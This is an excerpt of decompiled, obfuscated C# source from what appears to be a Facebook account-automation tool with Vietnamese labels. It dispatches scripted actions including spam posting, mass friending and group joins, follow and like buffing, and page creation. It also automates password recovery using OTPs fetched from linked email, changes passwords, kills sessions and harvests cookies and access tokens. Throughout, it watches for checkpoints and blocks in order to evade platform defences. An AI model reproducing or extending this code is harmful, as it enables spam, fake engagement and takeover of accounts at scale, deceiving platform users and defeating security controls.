																num = D215D317(ref string_10, F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															break;
														case 2117563667u:
															if (text28 == "HDKhangSpam")
															{
																num = A488D29B(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
															}
															break;
														case 2081285240u:
															if (text28 == "HDChocBanBe")
															{
																num = method_99(F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															break;
														case 2079252553u:
															if (text28 == "HDPhanHoiBinhLuan")
															{
																num = FBA37B01(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
															}
															break;
														}
													}
												}
											}
											else
											{
												switch (num9)
												{
												case 2255824322u:
													if (text28 == "HDXoaNhatKyHoatDong")
													{
														num = method_41(F026CF29, string_4, a00DA00E, gClass2);
													}
													break;
												case 2230339588u:
													if (text28 == "HDBuffFollowCaNhan")
													{
														num = method_91(ref int_6, F026CF29, string_4, a00DA00E, gClass2, text25, 0);
													}
													break;
												case 2421286761u:
													if (text28 == "HDBaiVietNhom")
													{
														num = B29D350F(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2416405417u:
													if (text28 == "HDHuyLikePage")
													{
														num = method_61(F026CF29, string_4, a00DA00E, gClass2.method_4("nudSoLuongFrom"), gClass2.method_4("nudSoLuongTo"), gClass2.method_4("nudDelayFrom"), gClass2.method_4("nudDelayTo"), text25);
													}
													break;
												case 2277183375u:
													if (text28 == "HDRoiNhom")
													{
														num = method_77(F026CF29, string_4, a00DA00E, text16, gClass2.method_4("nudSoLuongFrom"), gClass2.method_4("nudSoLuongTo"), gClass2.method_4("nudDelayFrom"), gClass2.method_4("nudDelayTo"), gClass2.method_4("typeRoiNhom"), gClass2.method_5("ckbDieuKienThanhVien"), gClass2.method_4("nudThanhVienToiDa"), gClass2.method_5("ckbDieuKienTuKhoa"), gClass2.method_3("txtTuKhoa"), gClass2.method_3("txtIDNhomGiuLai"), gClass2.method_5("ckbDieuKienID"), gClass2.method_3("txtIdNhomRoi"), string_3, int_4, text25);
													}
													break;
												case 2553440797u:
													if (text28 == "HDCapNhatThongTin")
													{
														num = method_25(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2540878680u:
													if (text28 == "HDThamGiaNhomTuKhoa")
													{
														num = BE8E6DA5(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2703861858u:
													if (text28 == "HDChucMungSinhNhat")
													{
														num = method_100(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2680847194u:
													if (text28 == "HDScriptGemLogin")
													{
														num = method_82(F026CF29, string_4, a00DA00E, gClass2);
													}
													break;
												case 2653710823u:
													if (text28 == "HDSharePage")
													{
														num = method_90(ref B8231F, F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2837141903u:
													if (text28 == "HDBaiVietFanpage")
													{
														num = method_93(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2821037716u:
													if (text28 == "HDHuyKetBan")
													{
														num = method_79(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2924758840u:
													if (text28 == "HDMoiBanBeVaoNhom")
													{
														num = method_80(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2922412940u:
													if (text28 == "HDTaoPage")
													{
														num = EE04DA8C(ref string_11, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												case 2837258301u:
													if (text28 == "HDKichHoatPageVhh")
													{
														num = method_38(ref int_9, F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 3099572506u:
													if (text28 == "HDDangXuatThietBiCu")
													{
														num = B3979C29(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 2944435598u:
													if (text28 == "HDThamGiaNhomUid")
													{
														num = method_102(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												case 3375859832u:
													if (text28 == "HDDanhGiaPage")
													{
														num = DE21203E(F026CF29, string_4, a00DA00E, gClass2, text24, text25);
													}
													break;
												case 3255732838u:
													if (text28 == "HDDoiMatKhau")
													{
														num = method_34(ref A28D, F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 3169819074u:
													if (text28 == "HDCongKhaiBaiVietGanThe")
													{
														num = method_56(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												case 3550581772u:
													if (text28 == "HDPhanHoiTinNhan")
													{
														num = AB061B2C(F026CF29, string_4, a00DA00E, gClass2.method_4("nudSoLuongFrom"), gClass2.method_4("nudSoLuongTo"), gClass2.method_4("nudDelayFrom"), gClass2.method_4("nudDelayTo"), gClass2.method_3("txtTinNhan"), text25);
													}
													break;
												case 3427768725u:
													if (text28 == "HDBaiVietTrenTuong")
													{
														num = method_87(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 3656368709u:
													if (text28 == "HDUptopBaiViet")
													{
														num = D6061C0D(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												case 3609367991u:
													if (text28 == "HDAddMail")
													{
														num = method_28(ref F49BA, ref string_7, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												case 3598280146u:
													if (text28 == "HDKetBanNewfeed")
													{
														num = method_101(F026CF29, string_4, a00DA00E, gClass2.method_4("nudSoLuongFrom"), gClass2.method_4("nudSoLuongTo"), gClass2.method_4("nudDelayFrom"), gClass2.method_4("nudDelayTo"), text25);
													}
													break;
												case 3677432718u:
													if (text28 == "HDDangStory")
													{
														num = method_84(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 3671364376u:
													if (text28 == "HDThamGiaNhomGoiY")
													{
														num = method_66(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 3850864715u:
													if (text28 == "HDDangBai")
													{
														num = FF0555B3(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												case 3742679556u:
													if (text28 == "HDBaiVietNewsfeed")
													{
														num = CDB4A30A(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 3732058847u:
													if (text28 == "HDDangStatusV2")
													{
														num = method_63(F026CF29, string_4, a00DA00E, gClass2.method_4("nudSoLuongFrom", 1), gClass2.method_4("nudSoLuongTo", 1), gClass2.method_4("nudKhoangCachFrom"), gClass2.method_4("nudKhoangCachTo"), gClass2.method_4("nudWaitFrom"), gClass2.method_4("nudWaitTo"), gClass2.method_5("ckbVanBan"), gClass2.method_5("ckbAnh"), gClass2.method_1("txtPathAnh"), gClass2.method_4("nudSoLuongAnhFrom"), gClass2.method_4("nudSoLuongAnhTo"), gClass2.method_5("ckbDangAnhTheoThuTu"), gClass2.method_5("ckbTag"), gClass2.method_4("nudUidFrom"), gClass2.method_4("nudUidTo"), gClass2.method_5("ckbOnlyTagVNName"), text24, text25, ref int_5, gClass2);
													}
													break;
												case 3917587807u:
													if (text28 == "HDHuyLoiMoiKetBan")
													{
														num = A0B6040B(F026CF29, string_4, a00DA00E, gClass2.method_4("nudSoLuongFrom"), gClass2.method_4("nudSoLuongTo"), gClass2.method_4("nudDelayFrom"), gClass2.method_4("nudDelayTo"), text25);
													}
													break;
												case 3877387086u:
													if (text28 == "HDTuongTacLivestream")
													{
														num = E1167AA9(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												case 4062736188u:
													if (text28 == "HDXoaSdt")
													{
														num = method_35(ref string_6, F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 4054725761u:
													if (text28 == "HDXemStoryChiDinh")
													{
														num = method_83(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 3921961843u:
													if (text28 == "HDXoaTinNhan")
													{
														num = DDBA9D15(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 4167715081u:
													if (text28 == "HDHuyLienKetInstagram")
													{
														num = method_36(ref F539BB0C, F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 4095834327u:
													if (text28 == "HDXacNhanKetBan")
													{
														num = E6003DB0(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 4226158249u:
													if (text28 == "HDKetBanThanhVienNhom")
													{
														num = FF07E0B4(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 4198930712u:
													if (text28 == "HDXoaThietBiTinCay")
													{
														num = method_39(F026CF29, string_4, a00DA00E, gClass2, text25);
													}
													break;
												case 4189681400u:
													if (text28 == "HDSpamBaiViet")
													{
														num = method_94(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
													}
													break;
												}
											}
											goto end_IL_1d1d;
											IL_252a:
											num = D81BF72F(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
											end_IL_1d1d:;
										}
										catch (Exception exception_)
										{
											GClass6.smethod_57(exception_, dataTable2.Rows[0]["TenTuongTac"].ToString());
										}
									}
									catch (Exception exception_2)
									{
										GClass6.smethod_57(exception_2, "Tuong tac theo kich ban");
									}
									if (num != -4 && !a00DA00E.Boolean_6)
									{
										num = a00DA00E.method_122(bool_9: true);
										switch (num)
										{
										case -3:
											a00DA00E.GEnum2_0 = GEnum2.A63A5505;
											num2 = 1;
											goto end_IL_03a2;
										case -2:
											a00DA00E.GEnum2_0 = GEnum2.const_1;
											num2 = 1;
											goto end_IL_03a2;
										case -1:
											a00DA00E.GEnum2_0 = GEnum2.E0B2481F;
											method_124(F026CF29, GClass18.EB2AF72C("Checkpoint"));
											num2 = 1;
											goto end_IL_03a2;
										case 2:
											num2 = 0;
											goto end_IL_03a2;
										}
										num14++;
										continue;
									}
									a00DA00E.Boolean_6 = true;
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCheckBanBeGoiY") && string_5 == "")
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Check gợi ý kết bạn..."));
									string_5 = "Yes";
									a00DA00E.method_14("https://mobile.facebook.com/friends/center/suggestions/?mff_nav=1&ref=bookmarks");
									if (a00DA00E.method_16("return document.querySelectorAll('[data-sigil=\"m-add-friend-button-container\"]>div>div>div>a').length+''").ToString() == "0")
									{
										string_5 = "No";
									}
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCheckCreateProfile"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Check create profile..."));
									text2 = a00DA00E.EC39B39B("CanCreateSubProfile").ToLower();
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbAllowFollow"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Cho phe\u0301p ngươ\u0300i kha\u0301c follow..."));
									a00DA00E.method_92();
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbReviewTag"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Bật duyệt bài viết..."));
									C1B7C6B0(a00DA00E);
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbBatThongBaoDangNhap"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Bật thông báo đăng nhập..."));
									method_58(a00DA00E, F026CF29);
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCapNhatThongTin"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Cập nhật thông tin..."));
									method_117(a00DA00E, F026CF29, string_3, int_4);
								}
								method_14(F026CF29, string_4, a00DA00E);
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbWallPosts"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Check Wall posts..."));
									text7 = a00DA00E.method_144(GClass21.smethod_0("configInteractGeneral").method_4("nudWallPosts", 8));
									A5325FBA(F026CF29, "cWallPosts", text7, "wallPosts");
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbPublicPost"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Public posts..."));
									_ = a00DA00E.EC39B39B("PublicPost").ToLower() == "true";
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCauHinhTaiKhoan"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Cấu hình tài khoản..."));
									method_55(a00DA00E);
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCongKhaiBanBe"))
								{
									method_123(F026CF29, string_4 + "Public friend...");
									method_54(a00DA00E);
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbPrivateInfo"))
								{
									method_123(F026CF29, string_4 + "Private Info...");
									F700D483(a00DA00E);
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCheckPasswordCorrect"))
								{
									method_123(F026CF29, string_4 + "Check password...");
									string text29 = a00DA00E.RunCodeChrome("ReauthPassword('" + a00DA00E.String_3 + "')");
									text8 = ((!(text29 == "true")) ? text29 : "true");
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbDoiNgonNgu"))
								{
									string string_19 = GClass21.smethod_0("configInteractGeneral").method_1("cbbLanguage").Split('|')[0];
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đô\u0309i ngôn ngư\u0303..."));
									a00DA00E.B33FF529(string_19);
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCheckMetaVerified"))
								{
									method_123(F026CF29, string_4 + "Check Meta Verified...");
									text9 = a00DA00E.method_143();
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbLogOut"))
								{
									method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng xuất..."));
									E6BAAFB3(a00DA00E);
								}
								break;
							}
						}
					}
					goto end_IL_03a2;
					IL_0528:
					a00DA00E = E53C74AB(F026CF29, string_4, FE08F206, int_3, string_3, int_4);
					if (a00DA00E == null || E638E032.smethod_3())
					{
						num2 = 1;
					}
					else
					{
						a00DA00E.CCBDF700 = F026CF29;
						a00DA00E.String_2 = text11;
						a00DA00E.D21BA33B = text10;
						a00DA00E.String_3 = text15;
						a00DA00E.String_4 = string_16;
						a00DA00E.String_5 = text16;
						a00DA00E.BBABFCAB = text17;
						a00DA00E.ECA5A53F = text12;
						a00DA00E.String_6 = text13;
						a00DA00E.String_7 = string_14;
						if (FE08F206.method_5("LoginTiktok"))
						{
							a00DA00E.method_14("https://tiktok.com/");
							a00DA00E.B524A80C(text16, "tiktok.com");
							a00DA00E.F49F5326();
							num2 = 1;
						}
						else
						{
							E3BE3D1D(a00DA00E);
							if (FE08F206.method_5("RecoverPass"))
							{
								int num15 = 0;
								int num16 = 3;
								string text30 = "";
								List<string> list = new List<string>();
								list.Add("[name=\"password_new\"]");
								list.Add("div:has([name=\"logMeOut\"]) input[type=\"text\"]");
								List<string> eDA3DB2A = list;
								string text31 = "[value=\"kill_sessions\"],[name=\"logMeOut\"]";
								while (true)
								{
									IL_0764:
									a00DA00E.method_14(text18);
									bool flag7 = false;
									int num17 = 0;
									while (true)
									{
										if (num17 < 60 && !a00DA00E.method_3() && !a00DA00E.method_4())
										{
											text30 = a00DA00E.D817272A(0.0, eDA3DB2A);
											if (!(text30 != ""))
											{
												if (!a00DA00E.method_28("[href*=\"/login/identify/?ctx=recover\"]") && !a00DA00E.method_28("[href=\"/login/identify?ctx=recover\"]") && !a00DA00E.method_28("[action=\"/ajax/login/help/identify.php?ctx=recover\"]"))
												{
													if (!a00DA00E.C892B1B0())
													{
														a00DA00E.method_40(1.0);
														num17++;
														continue;
													}
													method_123(F026CF29, "Checkpoint!");
													method_124(F026CF29, "Checkpoint");
													num2 = 1;
													break;
												}
												if (a00DA00E.method_28("[href*=\"/help/177066345680802\"]"))
												{
													method_123(F026CF29, string_4 + "Fb Block!");
													num2 = 1;
													break;
												}
												num15++;
												if (num15 >= num16)
												{
													method_123(F026CF29, string_4 + "Không lấy được otp!");
													num2 = 1;
													break;
												}
												method_123(F026CF29, string_4 + "Get otp...");
												string text32 = F2AFC01F.GetOtpFromEmail(2, text12, text13, string_14, 60, text10, text18);
												if (text32 == "fail")
												{
													text32 = method_53(a00DA00E3, F026CF29, 2, 60, text18);
												}
												if (text32.StartsWith("https"))
												{
													text18 = text32;
													goto IL_0764;
												}
											}
											else
											{
												flag7 = true;
											}
										}
										bool flag8 = false;
										if (flag7)
										{
											flag7 = false;
											a00DA00E.method_40(2.0);
											string text33 = DF0DF2A9();
											a00DA00E.D4AB1315(text30, text33);
											a00DA00E.method_41(2, 3);
											if (GClass21.smethod_0("configGeneral").method_5("ckbKillSession") && a00DA00E.method_28(text31))
											{
												flag8 = true;
												a00DA00E.F51C9FAA(text31);
											}
											a00DA00E.method_23(text30);
											method_129(text11, "pass", F026CF29, "cPassword", text33);
											a00DA00E.String_3 = text33;
											int num18 = 0;
											while (num18 < 60)
											{
												string text34 = a00DA00E.method_13();
												if (text34.Contains("facebook.com/secured_action/block/?action=password_change"))
												{
													method_129(text11, "pass", F026CF29, "cPassword", text15);
													a00DA00E.String_3 = text15;
													break;
												}
												if (text34.Contains("facebook.com/two_step_verification/two_factor/"))
												{
													flag7 = true;
													break;
												}
												if (text34.Contains("facebook.com/checkpoint/"))
												{
													flag7 = true;
													break;
												}
												if (text34.Contains("facebook.com/si/actor_experience/actor_gateway"))
												{
													flag7 = true;
													break;
												}
												string text35 = a00DA00E.D817272A(0.0, new List<string> { "[name=\"approvals_code\"]", "#MComposer", "[href*=\"facebook.com/secure_account_learn_more\"]", "[name=\"manage-sessions\"]", "#back[href=\"//www.facebook.com/\"]" });
												if (text35 != "")
												{
													if (text35 == "[name=\"approvals_code\"]" && GClass21.smethod_0("configGeneral").method_5("ckbKillSession") && !flag8)
													{
														a00DA00E.D4AB1315(text35, GClass6.smethod_62(a00DA00E.String_4));
														a00DA00E.method_23(text35);
														a00DA00E.F51C9FAA("[name=\"submit[Continue]\"]");
														a00DA00E.method_40(2.0);
														method_76(a00DA00E);
													}
													flag7 = ((!(text35 == "#back[href=\"//www.facebook.com/\"]")) ? true : false);
													break;
												}
												if (a00DA00E.method_28("[name=\"submit_action\"]"))
												{
													a00DA00E.method_41(2, 3);
													a00DA00E.F51C9FAA("[name=\"submit_action\"]");
													if (a00DA00E.method_28("[value=\"OK\"]", 10.0))
													{
														a00DA00E.method_41(2, 3);
														a00DA00E.F51C9FAA("[value=\"OK\"]");
													}
													flag7 = true;
													break;
												}
												if (a00DA00E.method_28("[data-sigil=\"m_login_email\"]"))
												{
													break;
												}
												if (a00DA00E.C892B1B0())
												{
													method_124(F026CF29, "Checkpoint");
													flag7 = true;
													break;
												}
												if (!a00DA00E.method_28("[href*=\"/help/177066345680802\"]"))
												{
													a00DA00E.method_40(1.0);
													num18++;
													continue;
												}
												method_123(F026CF29, string_4 + "Fb Block!");
												num2 = 1;
												goto end_IL_03a2;
											}
										}
										if (flag7)
										{
											if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetCookie") || text16 == "")
											{
												text16 = a00DA00E.method_35();
												if (text16 != "")
												{
													A5325FBA(F026CF29, "cCookies", text16, "cookie1");
												}
											}
											method_134(F026CF29, 2);
											method_123(F026CF29, string_4 + "Khôi phục mật khẩu thành công!");
										}
										else
										{
											method_134(F026CF29, 1);
											method_123(F026CF29, string_4 + "Khôi phục mật khẩu thất bại!");
										}
										num2 = 1;
										break;
									}
									break;
								}
							}
							else
							{
								method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đang đăng nhâ\u0323p..."));
								text21 = "https://www.facebook.com/";
								switch (GClass21.smethod_0("configInteractGeneral").method_4("typeBrowserLogin"))
								{
								case 2:
									text21 = "https://mbasic.facebook.com";
									break;
								case 0:
									text21 = "https://m.facebook.com/";
									break;
								}
								if (FE08F206.method_5("Unlock956") && (FE08F206.method_4("TypeUnlock956") == 2 || FE08F206.method_4("TypeUnlock956") == 3))
								{
									text21 = "https://www.facebook.com/";
								}
								else if (FE08F206.method_5("Unlock282"))
								{
									text21 = "https://www.facebook.com/";
								}
								if (!a00DA00E.method_13().Contains("facebook.com"))
								{
									a00DA00E.method_14(text21);
									if (a00DA00E.method_35().Contains("i_user"))
									{
										a00DA00E.method_34("i_user");
										a00DA00E.method_14(text21);
										a00DA00E.method_49();
										a00DA00E.method_47();
									}
								}
								a00DA00E.method_54();
								if (!(a00DA00E.String_9 != ""))
								{
									goto IL_0cbe;
								}
								a00DA00E.method_40(2.0);
								if (!(a00DA00E.method_5() == "<html><head></head><body></body></html>"))
								{
									goto IL_0cbe;
								}
								num2 = 1;
								method_123(F026CF29, string_4 + "Proxy yêu cầu User/Pass!");
							}
						}
					}
					end_IL_03a2:;
				}
				catch (Exception exception_3)
				{
					method_123(F026CF29, string_4 + GClass18.EB2AF72C("Lô\u0303i không xa\u0301c đi\u0323nh!"));
					num2 = 1;
					GClass6.smethod_56(a00DA00E, exception_3, GClass18.EB2AF72C("Lô\u0303i không xa\u0301c đi\u0323nh!"));
				}
			}
			if (a00DA00E != null && a00DA00E.GEnum2_0 == GEnum2.E0B2481F && GClass21.smethod_0("configInteractGeneral").method_5("ckbLogOut"))
			{
				method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng xuất..."));
				string input = a00DA00E.method_46("https://mbasic.facebook.com/help/");
				string value = Regex.Match(input, "href=\"(/logout\\.php.*?)\"").Groups[1].Value;
				a00DA00E.method_46("https://mbasic.facebook.com" + value.Replace("&amp;", "&"));
				a00DA00E.method_14("https://mbasic.facebook.com");
			}
			string text36 = "";
			if (num2 == 1)
			{
				if (a00DA00E != null)
				{
					if (a00DA00E.GEnum2_0 == GEnum2.E0B2481F)
					{
						method_75(a00DA00E, text10, 0);
					}
					switch (a00DA00E.GEnum2_0)
					{
					default:
						text36 = method_130(F026CF29);
						break;
					case GEnum2.const_1:
					case GEnum2.E0B2481F:
					case GEnum2.A63A5505:
						method_134(F026CF29, 1);
						text36 = GClass29.E8A75A9A(a00DA00E.GEnum2_0);
						text16 = a00DA00E.method_35();
						break;
					}
				}
				else
				{
					text36 = method_130(F026CF29);
				}
			}
			else if (GClass6.IsUid(text10) && ADBF772A.smethod_5(text10).StartsWith("0|"))
			{
				method_124(F026CF29, "Die");
				text36 = GClass18.EB2AF72C("Tài khoản Die!");
			}
			else
			{
				a00DA00E.GEnum2_0 = GEnum2.const_0;
				a00DA00E.method_118(D3B54080: true);
				switch (a00DA00E.GEnum2_0)
				{
				case GEnum2.const_1:
				case GEnum2.E0B2481F:
				case GEnum2.A63A5505:
					method_134(F026CF29, 1);
					text36 = GClass29.E8A75A9A(a00DA00E.GEnum2_0);
					text16 = a00DA00E.method_35();
					break;
				}
			}
			a00DA00E3.method_31();
			if (FE08F206.method_5("OpenBrowser"))
			{
				if (!flag && GClass21.smethod_0("configOpenBrowser").method_5("isAutoCloseChromeLoginFail"))
				{
					method_49(F026CF29, string_4, a00DA00E);
				}
				else
				{
					if (GClass21.smethod_0("configOpenBrowser").method_5("ckbAutoOpenLink"))
					{
						a00DA00E.method_14(GClass21.smethod_0("configOpenBrowser").method_1("txtLink"));
					}
					if (GClass21.smethod_0("configOpenBrowser").method_5("ckbLoginHotmail") && (text12.Contains("hotmail") || text12.Contains("outlook")))
					{
						a00DA00E.method_38("https://outlook.live.com");
						string json2 = a00DA00E.method_86(text12, text13, text14, string_15);
						JObject jObject = JObject.Parse(json2);
						if (!Convert.ToBoolean(jObject["success"]))
						{
							text36 = string_4 + jObject["error"]!.ToString() + "!";
						}
						else
						{
							if (jObject["mailRecover"]!.ToString() != "" && jObject["mailRecover"]!.ToString() != text14)
							{
								text14 = jObject["mailRecover"]!.ToString();
								string_15 = jObject["passMailRecover"]!.ToString();
								A5325FBA(F026CF29, "cMailRecovery", text14, "mailrecovery");
								A5325FBA(F026CF29, "cPassMailRecovery", string_15, "passmailrecovery");
							}
							if (text13 != jObject["passmail"]!.ToString())
							{
								text13 = jObject["passmail"]!.ToString();
								A5325FBA(F026CF29, "cPassMail", text13, "passmail");
							}
							text36 = string_4 + "Login hotmail success!";
						}
					}
				}
			}
			else
			{
				try
				{
					if (a00DA00E != null)
					{
						if (!a00DA00E.method_3() && !E638E032.smethod_3() && GClass21.smethod_0("configGeneral").method_5("ckbDelayCloseChrome"))
						{
							D6AECB1B(F026CF29, string_4 + GClass18.EB2AF72C("Đóng tri\u0300nh duyê\u0323t sau {time}s..."), GClass21.smethod_0("configGeneral").method_4("nudDelayCloseChromeFrom", 1), GClass21.smethod_0("configGeneral").method_4("nudDelayCloseChromeTo", 1));
						}
						method_49(F026CF29, string_4, a00DA00E);
					}
				}
				catch
				{
				}
			}
			string text37 = "";
			if (text4 != "")
			{
				text37 = text37 + "- " + text4;
			}
			if (string_5 != "")
			{
				text37 = text37 + "- " + GClass18.EB2AF72C("Gợi ý Kb: ") + string_5;
			}
			if (string_6 != "")
			{
				text37 = text37 + "- " + GClass18.EB2AF72C("Xóa Sđt: ") + string_6;
			}
			if (F49BA != "")
			{
				text37 = text37 + "- Add mail: " + F49BA;
			}
			if (string_7 != "")
			{
				text37 = text37 + "- Xóa mail: " + string_7;
			}
			if (A28D != "")
			{
				text37 = text37 + "- Đổi pass: " + A28D;
			}
			if (string_8 != "")
			{
				text37 = text37 + "- Đổi tên: " + string_8;
			}
			if (text5 != "")
			{
				text37 = text37 + "- Up avatar: " + text5;
			}
			if (string_9 != "")
			{
				text37 = text37 + "- Up cover: " + string_9;
			}
			if (string_10 != "")
			{
				text37 = text37 + "- 2FA: " + string_10;
			}
			if (string_11 != "")
			{
				text37 = text37 + "- Tạo page: " + string_11;
			}
			if (B8231F != "")
			{
				text37 = text37 + "- Share page: " + B8231F;
			}
			if (a00DA00E?.Boolean_6 ?? false)
			{
				text37 += "- Fb Block";
				if (method_132(F026CF29, "cFbBlock") == "")
				{
					A5325FBA(F026CF29, "cFbBlock", "Yes", "fbBlock");
				}
			}
			if (C6B > -1)
			{
				text37 = text37 + "- Share: " + C6B;
			}
			if (num3 > -1)
			{
				text37 = text37 + "- Job success: " + num3;
				method_126(F026CF29, num3);
			}
			if (text6 != "")
			{
				text37 = text37 + " (" + text6 + ")";
			}
			if (E638E032.bool_0)
			{
				if (int_8 > -1)
				{
					text37 = text37 + "- Comment: " + int_8;
				}
				if (BF15BB > -1)
				{
					text37 = text37 + "- Share: " + BF15BB;
				}
			}
			if (int_9 > -1)
			{
				text37 = text37 + "- Active page: " + int_9;
			}
			if (int_10 > -1)
			{
				text37 = text37 + "- Reel: " + int_10;
			}
			if (F539BB0C != "")
			{
				text37 = text37 + "- Unlink IG: " + F539BB0C;
			}
			if (string_12 != "")
			{
				text37 = text37 + "- Liên kết IG: " + string_12;
			}
			if (text7 != "")
			{
				text37 = text37 + "- Wall posts: " + text7;
			}
			if (string_13 != "")
			{
				text37 = text37 + "- ProfessionalMode: " + string_13;
			}
			if (text2 != "")
			{
				text37 = text37 + "- Create profile: " + text2;
			}
			if (text8 != "")
			{
				text37 = text37 + "- Check password: " + text8;
			}
			if (text9 != "")
			{
				text37 = text37 + "- Meta verified: " + text9;
			}
			string text38 = text36;
			string text39 = text38;
			if (!(text39 == ""))
			{
				method_123(F026CF29, string_4 + text36);
			}
			else
			{
				string text40 = "";
				if (int_7 > -1)
				{
					text40 = text40 + " -Like page: " + int_7;
				}
				if (int_6 > -1)
				{
					text40 = text40 + " -Follow: " + int_6;
				}
				method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đã tương tác xong!") + (flag3 ? "- Facebook spam!" : "") + text40 + ((text3 != "") ? ("- " + text3) : "") + text37 + " [" + d49647B.method_0() + "(s)]");
				A5325FBA(F026CF29, "cInteractEnd", DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss"), "interactEnd");
				if (method_131(F026CF29) != "Changed pass")
				{
					method_124(F026CF29, "Live");
				}
			}
			if (E638E032.smethod_3())
			{
				method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đã dừng!"));
			}
			if (flag2 && Directory.Exists(GClass21.smethod_3() + "\\" + text) && text != "")
			{
				string fB3E = GClass21.smethod_3() + "\\" + text;
				string f81C9F = GClass21.smethod_3() + "\\" + text10;
				if (!GClass6.D1A8A6A0(fB3E, f81C9F) && GClass6.E538A489(fB3E, f81C9F))
				{
					GClass6.DeleteFolder(fB3E);
				}
			}
			E1B4BF87(EAAA, class10_, gclass4_, AB38119B);
		}
		catch (Exception ex2)
		{
			if (ex2.ToString().Contains("Thread was being aborted."))
			{
				try
				{
					a00DA00E3.method_31();
					method_49(F026CF29, string_4, a00DA00E);
					method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đã tương tác xong!") + " [" + d49647B.method_0() + "(s)]");
					method_127(F026CF29, "cInteractEnd", DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss"));
					C68154AC.smethod_9(text11, "interactEnd", DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss"));
					E1B4BF87(EAAA, class10_, gclass4_, AB38119B);
				}
				catch (Exception)
				{
				}
			}
		}
	}

	private void method_14(int int_3, string string_2, A00DA00E a00DA00E_0)
	{
		if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetToken"))
		{
			method_123(int_3, string_2 + "Get token...");
			string text = "";
			switch (GClass21.smethod_0("configInteractGeneral").method_4("typeToken"))
			{
			case 0:
				text = a00DA00E_0.C1037035();
				break;
			case 1:
				text = a00DA00E_0.method_77();
				break;
			case 2:
				text = a00DA00E_0.method_76();
				break;
			case 3:
				text = a00DA00E_0.D0A80490();
				break;
			case 4:
				text = a00DA00E_0.AB2C9839();
				break;
			}
			if (text != "")
			{
				A5325FBA(int_3, "cToken", text, "token");
			}
		}
	}

	private int DE21203E(int C105C2B1, string string_2, A00DA00E a00DA00E_0, GClass8 C39919A0, string EA06E23A, string string_3)
	{
		string text = C39919A0.method_1("txtUid");
		bool flag = C39919A0.method_5("ckbTuDongXoaNoiDung");
		string text2 = "";
		if (dictionary_21[EA06E23A].Count <= 0)
		{
			return 0;
		}
		if (!flag)
		{
			text2 = dictionary_21[EA06E23A].smethod_7();
		}
